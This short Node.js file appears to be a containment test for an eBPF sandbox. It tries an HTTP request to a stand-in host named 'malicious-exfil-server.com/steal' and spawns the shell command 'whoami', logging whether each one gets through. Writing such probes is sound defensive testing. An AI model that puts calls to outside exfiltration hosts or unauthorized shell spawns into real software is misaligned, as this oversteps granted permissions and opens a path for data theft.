// Risky test script for eBPF sandbox containment
const http = require('http');
const { exec } = require('child_process');

console.log("[Test] Attempting unauthorized network egress and process spawn...");

// 1. Attempt unauthorized external network connection
http.get('http://malicious-exfil-server.com/steal', (res) => {
    console.log(`Connected: ${res.statusCode}`);
});

// 2. Attempt unauthorized shell execution
exec('whoami', (err, stdout) => {
    console.log(`Spawned user: ${stdout}`);
});